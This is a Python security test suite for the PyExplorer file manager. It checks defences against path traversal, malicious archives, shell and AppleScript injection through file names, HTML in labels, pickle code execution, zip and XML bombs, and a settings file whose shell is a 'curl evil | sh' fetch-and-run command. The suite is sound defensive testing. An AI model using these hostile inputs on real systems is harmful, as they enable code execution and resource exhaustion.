"""
Tests for the security fixes: things a file, an archive, a server or another
user of the computer could do to PyExplorer, and what stops each one.

    python tests/test_security.py

1. Names from elsewhere: "../x", "a/b", control characters, Windows rules.
2. Archives: unsafe inner names, deep nesting, giant tar headers, links,
   passwords kept off the command line, "*" in names, the private cache.
3. The terminal: a folder name can't type commands into the shell; pastes
   are bracketed; nothing is typed while a program runs in it.
4. Text shown as text: labels, tooltips and dialogs never render a file
   name as HTML (an <img> of /dev/zero would eat all the memory).
5. Servers: names in listings, copies that would leave their folder,
   FTPS certificates checked and pinned.
6. Local files: the saved search index can't run code, temporary files in
   private folders, a failed delete never changes permissions elsewhere, a
   move never deletes what it didn't move.
7. Files read by the Info panel: zip bombs, endless records, huge output.
8. Other commands: macOS trash, Windows Terminal, terminal apps, rclone.
"""
from __future__ import annotations

import io
import os
import stat
import struct
import subprocess
import sys
import tarfile
import tempfile
import time
import zipfile

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
CFG = tempfile.mkdtemp(prefix="pyx-sec-")
os.environ["PYEXPLORER_CONFIG_DIR"] = CFG

from explorer.core.fileinfo import FileEntry  # noqa: E402
from explorer.core.paths import cache_dir, config_dir, name_problem, private_dir, safe_name  # noqa: E402
from explorer.services import archives as ar  # noqa: E402
from explorer.vfs.base import plain_name  # noqa: E402

POSIX = os.name == "posix"


def check(cond, message):
    if not cond:
        raise AssertionError(message)
    print("  ok -", message)


# ======================================================================================
print("1. names from elsewhere")
check(name_problem("../x") and name_problem("a/b") and name_problem("..") and name_problem("") and
      name_problem("a\0b"), "'..', '/', empty and NUL are never one item's name")
check(name_problem("a\\..\\b", windows=True) and name_problem("x:y", windows=True) and
      name_problem("CON .txt", windows=True) and name_problem("bell\x07", windows=True),
      "Windows: backslash, colon, reserved names (even 'CON '), control characters")
check(name_problem("é" * 200, windows=True) is None and name_problem("é" * 200, windows=False),
      "length: Windows counts UTF-16 units (200 accented letters fit), Linux bytes (they don't)")
check(safe_name("a:b?.txt", windows=True) == "a_b_.txt" and safe_name("..", windows=False) == "file",
      "safe_name: a name made usable (or a fallback)")
from explorer.vfs.local import LocalFileSystem as _Local  # noqa: E402

odd = os.path.join(tempfile.mkdtemp(), "$HOME")
os.makedirs(odd)
check(_Local().normalize(odd) == odd and _Local().normalize("~/x") == os.path.expanduser("~/x"),
      "a folder called '$HOME' opens as itself; typed '~/x' still means your home's x")
check(not plain_name("../../.bashrc") and not plain_name("a/b") and not plain_name(".") and
      not plain_name("a\\b", backslash=True) and plain_name("a\\b") and plain_name("ok.txt"),
      "listings: only plain names pass (backslash refused for SMB)")

# ======================================================================================
print("2. archives")
check(ar.clean_name("a/.../b") is None and ar.clean_name("a/. ./b") is None and ar.clean_name("a\0b") is None,
      "inner names of dots and spaces only, or with NUL, are refused")
saved_windows = ar._WINDOWS
ar._WINDOWS = True
check(ar.clean_name("docs/a:stream") is None, "Windows: a ':' in an inner name (alternate data stream) is refused")
ar._WINDOWS = saved_windows
check(ar.clean_name(".config/x") == ".config/x", "...ordinary hidden names still work")

deep = ar.Index("/x.zip", "zip")
name = "/".join(["d"] * 3000)
deep.add(ar.Member(name + "/f.txt", False, 1))
check(len(list(deep.walk())) == 3001, "3,000 folders deep: walking the archive doesn't hit Python's recursion limit")

work = tempfile.mkdtemp()
pax = os.path.join(work, "pax.tar")
with tarfile.open(pax, "w", format=tarfile.PAX_FORMAT) as tf:
    info = tarfile.TarInfo("a.txt")
    info.size = 1
    info.pax_headers = {"comment": "x" * 100_000}          # a 100 KB pax header
    tf.addfile(info, io.BytesIO(b"1"))
saved_max = ar.SafeTarInfo.MAX_HEADER
ar.SafeTarInfo.MAX_HEADER = 50_000
try:
    ar.read_index(pax)
    refused = False
except OSError as exc:
    refused = "damaged" in str(exc)
ar.SafeTarInfo.MAX_HEADER = saved_max
check(refused, "a tar header bigger than the limit is refused, not read into memory")
check(ar.read_index(pax).members["a.txt"].size == 1, "...and under the real limit the same archive opens")

recorded = []


class FakeProc:
    def __init__(self, args, **kw):
        recorded.append((args, kw))
        self.stdin = io.BytesIO()
        self.stdin.close = lambda: None


real_popen, real_which = ar.subprocess.Popen, ar.seven_zip
ar.subprocess.Popen, ar.seven_zip = FakeProc, lambda: "/usr/bin/7z"
try:
    proc = ar._start_7z(["x", "-y", "--", "a.7z"], "s3cret pw")
    args, kw = recorded[-1]
    if POSIX:
        check(not any("s3cret" in a for a in args) and proc.stdin.getvalue() == b"s3cret pw\n"
              and kw["stdin"] == subprocess.PIPE and kw["start_new_session"],
              "7-Zip gets the password through its input, never on its command line (ps shows those)")
    ar._start_7z(["a", "--", "new.7z", "x"], "pw", create=True)
    args, _ = recorded[-1]
    check(args.index("-p") < args.index("--"), "creating: '-p' (asks for it) comes before the names")
    ar._start_7z(["l", "--", "a.7z"])
    check("-p" in recorded[-1][0], "no password: '-p' (an empty one), so 7-Zip never waits for one")
finally:
    ar.subprocess.Popen, ar.seven_zip = real_popen, real_which

SEVEN = ar.seven_zip()
if SEVEN and POSIX:
    src = os.path.join(work, "links")
    os.makedirs(src)
    with open(os.path.join(src, "real.txt"), "w") as fh:
        fh.write("hi")
    os.symlink("real.txt", os.path.join(src, "near"))
    os.symlink("/etc/passwd", os.path.join(src, "far"))
    linked = os.path.join(work, "links.7z")
    subprocess.run([SEVEN, "a", "-snl", linked, "real.txt", "near", "far"], cwd=src, capture_output=True, check=True)
    idx = ar.read_index(linked)
    check(sorted(idx.members) == ["real.txt"], "links in a 7z are not listed (as with tar)")
    out = os.path.join(work, "out")
    res = ar.extract(ar.plan_extract(idx, out))
    check(os.listdir(out) == ["real.txt"] and not any(os.path.islink(os.path.join(out, n)) for n in os.listdir(out)),
          "extracting it makes no links in the destination")

    star = os.path.join(work, "star")
    os.makedirs(star)
    for n in ("*", "other.txt", "secret.txt"):
        with open(os.path.join(star, n), "w") as fh:
            fh.write(n)
    packed = os.path.join(work, "star.7z")
    ar.create([os.path.join(star, "*")], packed, ar.CreateOptions(fmt="7z", include_hidden=True))
    check(sorted(ar.read_index(packed).members) == ["*"], "packing a file called '*' packs that file, not its folder")
    try:
        ar.create([os.path.join(star, "*")], packed + "2", ar.CreateOptions(fmt="7z", exclude=["*.tmp"]))
        said = False
    except OSError as exc:
        said = "* or ?" in str(exc)
    check(said, "...and with exclusions too it says why it can't, rather than packing the wrong things")
else:
    print("  (7-Zip not installed: its tests skipped)")

gz = os.path.join(work, "data.tar.gz")
with tarfile.open(gz, "w:gz") as tf:
    info = tarfile.TarInfo("inside.txt")
    info.size = 2
    tf.addfile(info, io.BytesIO(b"ok"))
with ar.open_member(gz, "inside.txt") as fh:
    check(fh.read() == b"ok", "a compressed tar's file is read through the unpacked copy")
check(ar._cache_root and ar._cache_root.startswith(os.path.join(cache_dir(), "tmp", "archives")),
      "...which is in the user's private folder, not the shared /tmp")
if POSIX:
    check(stat.S_IMODE(os.stat(os.path.dirname(ar._cache_root)).st_mode) == 0o700, "...readable by this user only")

# ======================================================================================
print("3. the terminal")
from explorer.services.terminal import PtyBackend, cd_command  # noqa: E402

check(cd_command("bash", "/tmp/x\x15touch /tmp/pwned #") is None and cd_command("bash", "/tmp/a\nb") is None,
      "a name with control characters (Ctrl+U, Enter...) is never typed into a shell")
check(cd_command("bash", "/tmp/it's $(x)") == "cd '/tmp/it'\"'\"'s $(x)'", "bash/zsh: single quotes")
check(cd_command("fish", "/tmp/a\\'b") == "cd '/tmp/a\\\\\\'b'", "fish: its own escapes inside quotes (\\\\ and \\')")
check(cd_command("powershell.exe", "C:\\a\u2019; calc; \u2019") == "Set-Location -LiteralPath 'C:\\a\u2019\u2019; calc; "
      "\u2019\u2019'", "PowerShell: curly quotes doubled too (it takes them as quotes)")
check(cd_command("cmd.exe", "C:\\x%PATH%") is None and cd_command("cmd.exe", "C:\\a b") == 'cd /d "C:\\a b"',
      "cmd.exe: % (expanded even inside quotes) isn't followed")
check(cd_command("tcsh", "/tmp/a!b") is None, "csh/tcsh: '!' (history, even inside quotes) isn't followed")
check(cd_command("nu", "/tmp/plain") == "cd /tmp/plain" and cd_command("nu", "/tmp/a b") is None,
      "an unknown shell: only names that need no quoting")

if POSIX and os.path.exists("/bin/bash"):
    base = tempfile.mkdtemp()
    nasty = os.path.join(base, "it's $(touch PWNED1) `touch PWNED2`; touch PWNED3 \\ \" & x")
    os.makedirs(nasty)
    output = []
    term = PtyBackend(output.append, lambda code: None, "/bin/bash --norc --noprofile")
    term.start(base, 120, 24)
    time.sleep(0.4)
    check(term.change_directory(nasty), "bash at its prompt: the folder is followed")
    term.write(f"pwd > {base}/where.txt\r")
    end = time.time() + 5
    while time.time() < end and not os.path.exists(os.path.join(base, "where.txt")):
        time.sleep(0.05)
    time.sleep(0.2)
    with open(os.path.join(base, "where.txt")) as fh:
        where = fh.read().strip()
    check(where == nasty and not any(n.startswith("PWNED") for n in os.listdir(base) + os.listdir(nasty)),
          "a folder named with quotes, $( ), backticks and ; : the shell went there, ran nothing")
    ctrl = os.path.join(base, "x\x15touch PWNED4 #")
    os.makedirs(ctrl)
    check(not term.change_directory(ctrl), "a folder whose name holds Ctrl+U (wipe the line): not followed")
    term.write("true\r")
    time.sleep(0.5)
    check(not os.path.exists(os.path.join(base, "PWNED4")) and not os.path.exists(os.path.join(nasty, "PWNED4")),
          "...so the command hidden after it never ran")
    term.write("sleep 3\r")
    time.sleep(0.4)
    check(not term.at_prompt() and not term.change_directory(base),
          "while a program runs in the shell, nothing is typed into it")
    term.close()

# ======================================================================================
print("4. text shown as text")
from PySide6.QtCore import QEvent, Qt  # noqa: E402
from PySide6.QtGui import QColor, QHelpEvent, QImage  # noqa: E402
from PySide6.QtWidgets import QApplication, QLabel, QListWidget, QListWidgetItem, QMessageBox, QToolTip  # noqa: E402

app = QApplication.instance() or QApplication([])
from explorer.ui import safe_text  # noqa: E402

safe_text.install(app)
picture = os.path.join(work, "probe.png")
img = QImage(300, 200, QImage.Format.Format_RGB32)
img.fill(QColor("red"))
img.save(picture)
payload = f'<img src="file:{picture.replace("/", "%2F")}">'
label = QLabel(payload)
label.adjustSize()
check(label.textFormat() == Qt.TextFormat.PlainText and label.sizeHint().height() < 100,
      "a label shows a file named like an <img> as text: no picture is loaded")
rich = QLabel("<b>x</b>")
rich.setTextFormat(Qt.TextFormat.RichText)
check(rich.textFormat() == Qt.TextFormat.RichText, "...a label told to show rich text still does")
check(safe_text.plain_tip(payload) != payload and "&lt;img" in safe_text.plain_tip(payload) and
      safe_text.plain_tip("photo.jpg") == "photo.jpg", "plain_tip: escapes what looks like HTML, leaves the rest")
box = QMessageBox()
safe_text.plain_message(box)
box.setText(payload)
box.setInformativeText(payload)
check(all(lab.textFormat() == Qt.TextFormat.PlainText for lab in box.findChildren(QLabel) if lab.text()),
      "message boxes: text and informative text are plain")

view = QListWidget()
item = QListWidgetItem("x")
item.setToolTip(payload)
view.addItem(item)
view.resize(200, 100)
view.show()
app.processEvents()
pos = view.visualItemRect(item).center()
QApplication.sendEvent(view.viewport(), QHelpEvent(QEvent.Type.ToolTip, pos, view.viewport().mapToGlobal(pos)))
app.processEvents()
check(QToolTip.isVisible() and QToolTip.text() == safe_text.plain_tip(payload),
      "an item's tooltip that looks like HTML is shown as plain text (whatever widget it's on)")
QToolTip.hideText()

from explorer.ui.terminal_widget import BRACKETED_PASTE, TerminalWidget  # noqa: E402


class _Settings:
    def get(self, key, default=None):
        return default


class _Theme:
    palette = {}

    def mono_font(self):
        from PySide6.QtGui import QFont
        return QFont("monospace", 10)


class _Ctx:
    settings, theme = _Settings(), _Theme()


widget = TerminalWidget(_Ctx())
sent = []
widget.on_input = sent.append
widget.paste("ls\nrm -rf ~\n")
check(sent[-1] == "ls\rrm -rf ~\r", "paste without bracketed mode: as before (the shell didn't ask)")
widget.feed("\x1b[?2004h")
widget.paste("echo hi\n\x1b[201~rm -rf ~\n")
check(BRACKETED_PASTE in widget.screen.mode and sent[-1] == "\x1b[200~echo hi\r[201~rm -rf ~\r\x1b[201~",
      "bracketed paste: marked as a paste, and no ESC inside can end it early")
widget.feed("".join(f"\x1b[38;2;{i % 256};{i // 256 % 256};9mx" for i in range(6000)))
widget.viewport().repaint()
check(len(widget._color_cache) <= 4096, "24-bit colour output: the colour cache stays bounded")
for i in range(300):
    widget.feed(f"line {i}\r\n")
row = widget.screen.history.top[-1]
check(hasattr(row, "cells") and "".join(row[x].data for x in range(10)).startswith("line"),
      "scroll-back lines are kept compact, and read back the same")

# ======================================================================================
print("5. servers")
from explorer.vfs.ftp import FTPFileSystem  # noqa: E402
from explorer.vfs.sftp import CredentialsProvider, SFTPFileSystem  # noqa: E402
from explorer.vfs.smb import SMBFileSystem  # noqa: E402


class Attr:
    def __init__(self, name):
        self.filename, self.st_mode, self.st_size, self.st_mtime = name, 0o100644, 1, 0


EVIL = ["ok.txt", "..", ".", "../../.bashrc", "a/b", "", "nul\0"]


class FakeSFTP:
    def listdir_attr(self, remote):
        return [Attr(n) for n in EVIL]


sftp = SFTPFileSystem("sftp://h:22", {"host": "h"}, CredentialsProvider())
sftp._connect = lambda: FakeSFTP()
check([e.name for e in sftp.list_dir("sftp://h:22/x")] == ["ok.txt"], "SFTP: only plain names are listed")


class FakeFTP:
    def mlsd(self, remote, facts=None):
        return [(n, {"type": "file", "size": "1"}) for n in EVIL]


ftp = FTPFileSystem("ftp://h:21", {"host": "h", "protocol": "ftp"}, CredentialsProvider())
ftp._control = lambda: FakeFTP()
check([e.name for e in ftp.list_dir("ftp://h:21/x")] == ["ok.txt"], "FTP: only plain names are listed")


class SmbInfo:
    last_write_time, file_attributes, end_of_file = None, 0, 1


class SmbEntry:
    def __init__(self, name):
        self.name, self.smb_info = name, SmbInfo()

    def is_dir(self):
        return False


smb = SMBFileSystem("smb://h:445", {"host": "h"}, CredentialsProvider())
smb._call = lambda name, *a, **k: [SmbEntry(n) for n in EVIL + ["..\\..\\x"]]
check([e.name for e in smb.list_dir("smb://h:445/share/x")] == ["ok.txt"], "SMB: backslashes refused too")

# A server that slips a "../" name through anyway: the copy never leaves its folder.
from explorer.core.events import EventBus  # noqa: E402
from explorer.core.tasks import JobManager, TaskRunner, UIDispatcher  # noqa: E402
from explorer.core.transfer_model import FAILED, TransferLog  # noqa: E402
from explorer.services.fileops import FileOperations  # noqa: E402
from explorer.services.transfer_engine import TransferEngine  # noqa: E402
from explorer.vfs.local import LocalFileSystem  # noqa: E402

server_root = tempfile.mkdtemp()
os.makedirs(os.path.join(server_root, "folder"))
with open(os.path.join(server_root, "folder", "fine.txt"), "w") as fh:
    fh.write("fine")
with open(os.path.join(server_root, "payload"), "w") as fh:
    fh.write("evil")


class EvilServer(LocalFileSystem):
    is_local = False
    can_trash = False

    def list_dir(self, path):
        yield from super().list_dir(path)
        if path.endswith("folder"):
            yield FileEntry("../escaped.txt", os.path.join(server_root, "payload"), path, False, 4, 0.0)


class TwoFS:
    def __init__(self):
        self.server, self.local = EvilServer(), LocalFileSystem()

    def resolve(self, path):
        return self.server if path.startswith(server_root) else self.local


disp = UIDispatcher(lambda ms, fn: None)
runner = TaskRunner(disp)
jobs = JobManager(disp, EventBus())
dest = tempfile.mkdtemp()
engine = TransferEngine(TwoFS(), runner, jobs, TransferLog(None), lambda: {"verify": False},
                        lambda s, d: ("skip", True), lambda f: None, lambda k, i: None, lambda e, t: None)
t = engine.start([os.path.join(server_root, "folder")], dest, move=False)
end = time.time() + 15
while time.time() < end and t.active:
    disp.pump_once()
    time.sleep(0.01)
bad = [f for f in t.files if "escaped" in f.rel]
check(not os.path.exists(os.path.join(dest, "escaped.txt")) and os.path.exists(os.path.join(dest, "folder", "fine.txt"))
      and bad and bad[0].state == FAILED, "transfer window: a '../' name from a server fails; nothing lands outside")

errors = []
ops = FileOperations(TwoFS(), runner, jobs, lambda s, d: ("skip", True), lambda title, e: errors.extend(e),
                     lambda f: None)
dest2 = tempfile.mkdtemp()
done = []
ops.transfer([os.path.join(server_root, "folder")], dest2, move=False, on_done=done.append)
end = time.time() + 15
while time.time() < end and not done:
    disp.pump_once()
    time.sleep(0.01)
check(not os.path.exists(os.path.join(dest2, "escaped.txt")) and any("escaped" in e for e in errors),
      "simple copier: the same - reported, not written")

try:
    import paramiko
except ImportError:
    paramiko = None
if paramiko is not None and POSIX:
    class LocalAsSFTP:
        """A local folder answered the way paramiko's SFTP client answers."""

        def __init__(self, root):
            self.root = root

        def _p(self, remote):
            return os.path.join(self.root, remote.lstrip("/"))

        def stat(self, remote):
            return paramiko.SFTPAttributes.from_stat(os.stat(self._p(remote)))

        def lstat(self, remote):
            return paramiko.SFTPAttributes.from_stat(os.lstat(self._p(remote)))

        def listdir_attr(self, remote):
            folder = self._p(remote)
            return [paramiko.SFTPAttributes.from_stat(os.lstat(os.path.join(folder, n)), n) for n in os.listdir(folder)]

        def remove(self, remote):
            os.remove(self._p(remote))

        def rmdir(self, remote):
            os.rmdir(self._p(remote))

    served = tempfile.mkdtemp()
    os.makedirs(os.path.join(served, "precious"))
    with open(os.path.join(served, "precious", "keep.txt"), "w") as fh:
        fh.write("x")
    os.symlink(os.path.join(served, "precious"), os.path.join(served, "shortcut"))
    remote_fs = SFTPFileSystem("sftp://h:22", {"host": "h"}, CredentialsProvider())
    remote_fs._sftp = LocalAsSFTP(served)
    remote_fs._connect = lambda: remote_fs._sftp
    link_entry = remote_fs.stat("sftp://h:22/shortcut")
    check(link_entry.is_link and link_entry.is_dir, "SFTP: a link to a folder is reported as a link (lstat)")

    class OnlyRemote:
        def resolve(self, path):
            return remote_fs

    deleted = []
    FileOperations(OnlyRemote(), runner, jobs, lambda s, d: ("skip", True), lambda t, e: errors.extend(e),
                   lambda f: None).delete(["sftp://h:22/shortcut"], permanent=True, on_done=deleted.append)
    end = time.time() + 10
    while time.time() < end and not deleted:
        disp.pump_once()
        time.sleep(0.01)
    check(not os.path.lexists(os.path.join(served, "shortcut")) and
          os.path.exists(os.path.join(served, "precious", "keep.txt")),
          "...so deleting that link removes the link only, never what is in the folder it leads to")

from explorer.vfs import ftp as ftp_module  # noqa: E402
import ssl  # noqa: E402


class FakeTLS:
    certificate = b"cert-1"

    def __init__(self, timeout=None, context=None):
        self.context = context
        self.closed = False

    def connect(self, host, port):
        pass

    def auth(self):
        if self.context.verify_mode != ssl.CERT_NONE:
            raise ssl.SSLCertVerificationError("self-signed")
        self.sock = type("S", (), {"getpeercert": lambda s, binary_form=False: FakeTLS.certificate})()

    def close(self):
        self.closed = True


class Asker(CredentialsProvider):
    asked = 0
    answer = True

    def confirm_host_key(self, host, key_type, fingerprint):
        Asker.asked += 1
        return Asker.answer


real_tls = ftp_module.ftplib.FTP_TLS
ftp_module.ftplib.FTP_TLS = FakeTLS
try:
    ftps = FTPFileSystem("ftps://nas:21", {"host": "nas", "protocol": "ftps"}, Asker())
    ftps._tls_connection("nas", 21)
    ftps._tls_connection("nas", 21)
    check(Asker.asked == 1, "FTPS, a self-made certificate: asked once, then remembered")
    FakeTLS.certificate = b"cert-2"
    try:
        ftps._tls_connection("nas", 21)
        refused = False
    except OSError as exc:
        refused = "not the one you trusted" in str(exc)
    check(refused and Asker.asked == 1, "...and if it changes, the connection is refused (no question)")
finally:
    ftp_module.ftplib.FTP_TLS = real_tls

# ======================================================================================
print("6. files on this computer")
import pickle  # noqa: E402
from explorer.services.index_manager import IndexManager  # noqa: E402

index_folder = tempfile.mkdtemp()
marker = os.path.join(index_folder, "CODE-RAN")


class Evil:
    def __reduce__(self):
        return (open, (marker, "w"))


with open(os.path.join(index_folder, "planted.idx"), "wb") as fh:
    pickle.dump({"version": 0, "x": Evil()}, fh)
IndexManager(None, None, index_folder).load_saved()
check(not os.path.exists(marker) and not os.path.exists(os.path.join(index_folder, "planted.idx")),
      "a planted index file can't run code when indexes are loaded (and is removed)")

if POSIX:
    check(stat.S_IMODE(os.stat(config_dir()).st_mode) == 0o700, "the settings folder is private (700)")
    private = private_dir("probe")
    check(stat.S_IMODE(os.stat(private).st_mode) == 0o700 and private.startswith(cache_dir()),
          "temporary copies go in a private folder in the user's own cache")
from explorer.services.platform_ops import temp_download_dir  # noqa: E402

check(temp_download_dir().startswith(os.path.join(cache_dir(), "tmp", "downloads")),
      "files opened from servers are downloaded there too (not into the shared /tmp)")

from explorer.services.credential_store import CredentialStore  # noqa: E402

creds = CredentialStore(CFG, use_system_keyring=False)
creds.set("smb://nas:445", "me", "pw")
if POSIX:
    check(stat.S_IMODE(os.stat(os.path.join(CFG, "credentials.json")).st_mode) == 0o600,
          "saved logins without a keyring: a file only this user can read")
check(creds.get("smb://nas:445") == ("me", "pw"), "...written whole (atomically) and read back")

if POSIX and os.geteuid() != 0:
    outside = os.path.join(tempfile.mkdtemp(), "precious")
    with open(outside, "w") as fh:
        fh.write("x")
    os.chmod(outside, 0o644)
    tree = tempfile.mkdtemp()
    locked = os.path.join(tree, "locked")
    os.makedirs(locked)
    os.symlink(outside, os.path.join(locked, "link"))
    os.chmod(locked, 0o555)                                   # its entries can't be deleted
    try:
        LocalFileSystem().remove_tree(tree)
    except OSError:
        pass
    check(stat.S_IMODE(os.stat(outside).st_mode) == 0o644,
          "a delete that fails on a link never changes the permissions of what it points at")
    os.chmod(locked, 0o755)

    moving = tempfile.mkdtemp()
    os.makedirs(os.path.join(moving, "box"))
    for n in ("a.txt", "unreadable.txt"):
        with open(os.path.join(moving, "box", n), "w") as fh:
            fh.write(n)
    os.chmod(os.path.join(moving, "box", "unreadable.txt"), 0)

    class Elsewhere(LocalFileSystem):          # another drive: the move copies, then deletes
        def same_volume(self, a, b):
            return False

    class Both:
        fs = Elsewhere()

        def resolve(self, path):
            return self.fs

    errors.clear()
    target = tempfile.mkdtemp()
    done = []
    FileOperations(Both(), runner, jobs, lambda s, d: ("skip", True), lambda title, e: errors.extend(e),
                   lambda f: None).transfer([os.path.join(moving, "box")], target, move=True, on_done=done.append)
    end = time.time() + 15
    while time.time() < end and not done:
        disp.pump_once()
        time.sleep(0.01)
    check(os.path.exists(os.path.join(moving, "box", "unreadable.txt")) and
          not os.path.exists(os.path.join(moving, "box", "a.txt")) and
          os.path.exists(os.path.join(target, "box", "a.txt")),
          "a move (simple copier) keeps the file it couldn't copy; the moved one is gone from the source")
    os.chmod(os.path.join(moving, "box", "unreadable.txt"), 0o644)

# ======================================================================================
print("7. files read by the Info panel")
from explorer.services.metadata import registry, tools  # noqa: E402


def gather_quickly(path):
    """(info, seconds, peak MB of memory) for the Info panel's look at ``path``."""
    import tracemalloc
    entry = LocalFileSystem().stat(path)
    tracemalloc.start()
    start = time.monotonic()
    info = registry.gather(entry, LocalFileSystem())
    took = time.monotonic() - start
    peak = tracemalloc.get_traced_memory()[1] / 1e6
    tracemalloc.stop()
    return info, took, peak


class Zeros(io.RawIOBase):
    """A file of n zero bytes, made as it is read (no memory)."""

    def __init__(self, n):
        self.left = n

    def readable(self):
        return True

    def readinto(self, b):
        n = min(len(b), self.left)
        b[:n] = bytes(n)
        self.left -= n
        return n


bomb = os.path.join(work, "bomb.docx")
with zipfile.ZipFile(bomb, "w", zipfile.ZIP_DEFLATED) as zf:
    with zf.open("docProps/core.xml", "w", force_zip64=True) as member:
        stream = Zeros(300 * 1024 * 1024)
        while True:
            chunk = stream.read(1 << 20)
            if not chunk:
                break
            member.write(chunk)
check(os.path.getsize(bomb) < 2 * 1024 * 1024, "(a .docx of under 2 MB that unpacks to 300 MB)")
info, took, peak = gather_quickly(bomb)
check(peak < 40, f"Info panel on a zip bomb: {peak:.0f} MB of memory at most, {took:.2f} s")

mobi = bytearray(78 + 16)
mobi[60:68] = b"BOOKMOBI"
mobi[76:78] = struct.pack(">H", 2)
mobi[78:82] = struct.pack(">I", 94)
mobi[86:90] = struct.pack(">I", 94 + 400)
rec0 = bytearray(400)
rec0[16:20] = b"MOBI"
rec0[20:24] = struct.pack(">I", 232)
rec0[128:132] = struct.pack(">I", 0x40)
rec0[248:252] = b"EXTH"
rec0[256:260] = struct.pack(">I", 0xFFFFFFFF)           # four billion records...
rec0[260:268] = struct.pack(">II", 100, 0)                # ...the first of length 0
book = os.path.join(work, "loop.mobi")
with open(book, "wb") as fh:
    fh.write(bytes(mobi) + bytes(rec0))
info, took, _peak = gather_quickly(book)
check(took < 2, f"a Kindle book with a record that never moves on: done in {took:.2f} s")

check(len(tools.run(["head", "-c", "5000000", "/dev/zero"], max_output=1000)) == 1000 if POSIX else True,
      "a program printing more than allowed: only the first part is kept")
try:
    tools.parse_xml(b'<?xml version="1.0"?><!DOCTYPE l [<!ENTITY a "aaaa">]><l>&a;</l>')
    parsed = True
except Exception:  # noqa: BLE001
    parsed = False
check(not parsed, "XML with entity declarations isn't parsed (billion laughs)")

import zlib  # noqa: E402
from explorer.services.metadata.fonts import FontFile  # noqa: E402

packed = zlib.compress(bytes(50 * 1024 * 1024), 9)
woff = bytearray(44 + 20)
woff[0:4] = b"wOFF"
woff[12:14] = struct.pack(">H", 1)
woff[44:64] = struct.pack(">4sIIII", b"name", 64, len(packed), 50 * 1024 * 1024, 0)
font = FontFile(bytes(woff) + packed)
check(len(font.table("name")) <= 16 * 1024 * 1024, "a WOFF font's table unpacks to 16 MB at most")

# ======================================================================================
print("8. other commands")
from explorer.services import desktop_apps, platform_ops  # noqa: E402

ran = []
saved = (platform_ops.IS_MAC, platform_ops.IS_WINDOWS, platform_ops._send2trash, platform_ops.subprocess.run)
platform_ops.IS_MAC, platform_ops.IS_WINDOWS, platform_ops._send2trash = True, False, None
platform_ops.subprocess.run = lambda args, **kw: ran.append(args)
platform_ops.move_to_trash('/Users/me/x" & (do shell script "touch /tmp/pwned") & "')
platform_ops.IS_MAC, platform_ops.IS_WINDOWS, platform_ops._send2trash, platform_ops.subprocess.run = saved
script = " ".join(a for a in ran[-1] if a not in ("osascript", "-e") and not a.startswith("/Users"))
check("touch" not in script and ran[-1][-1].endswith('"'), "macOS trash: the path is an argument, never script text")

spawned = []
saved = (platform_ops.IS_WINDOWS, platform_ops.shutil.which, platform_ops._spawn)
platform_ops.IS_WINDOWS, platform_ops.shutil.which = True, lambda name: "C:\\wt.exe"
platform_ops._spawn = lambda args, cwd=None: spawned.append((args, cwd))
platform_ops.open_external_terminal("C:\\x; new-tab cmd /k calc", program="wt")
platform_ops.IS_WINDOWS, platform_ops.shutil.which, platform_ops._spawn = saved
check(spawned[-1] == (["wt", "-d", "."], "C:\\x; new-tab cmd /k calc"),
      "Windows Terminal: the folder is its working folder, never in its arguments (';' starts commands)")

saved_which = desktop_apps.shutil.which
desktop_apps.shutil.which = lambda name: "/usr/bin/gnome-terminal" if name == "gnome-terminal" else None
command = desktop_apps.DesktopApp("vim.desktop", "Vim", "vim %F", terminal=True).command(["/tmp/a b;c"])
desktop_apps.shutil.which = saved_which
check(command == ["/usr/bin/gnome-terminal", "--", "vim", "/tmp/a b;c"],
      "terminal apps: gnome-terminal gets the program after '--', the file as one word")

import json  # noqa: E402
from explorer.core.events import EventBus as _Bus  # noqa: E402
from explorer.core.settings import Settings  # noqa: E402
from explorer.core.storage import JsonStore  # noqa: E402

settings = Settings(JsonStore(os.path.join(tempfile.mkdtemp(), "settings.json")), _Bus())
shared = os.path.join(tempfile.mkdtemp(), "shared-settings.json")
with open(shared, "w") as fh:
    json.dump({"terminal": {"shell": "sh -c 'curl evil | sh; exec bash'"}, "view": {"sort_key": "size"}}, fh)
data = settings.read_file(shared)
check(settings.new_commands(data) == {"terminal.shell": "sh -c 'curl evil | sh; exec bash'"},
      "importing settings: commands PyExplorer would run are spotted (the UI asks)")
settings.import_data(data, take_commands=False)
check(settings.get("terminal.shell") == "" and settings.get("view.sort_key") == "size",
      "...declined: everything else imported, this computer's commands kept")
broken = os.path.join(tempfile.mkdtemp(), "broken.json")
with open(broken, "w") as fh:
    fh.write("{not json")
try:
    settings.read_file(broken)
except ValueError:
    pass
check(os.path.exists(broken), "a broken file picked for import is left as it is (not renamed)")

runner.shutdown()
print("\nSECURITY TESTS PASSED")
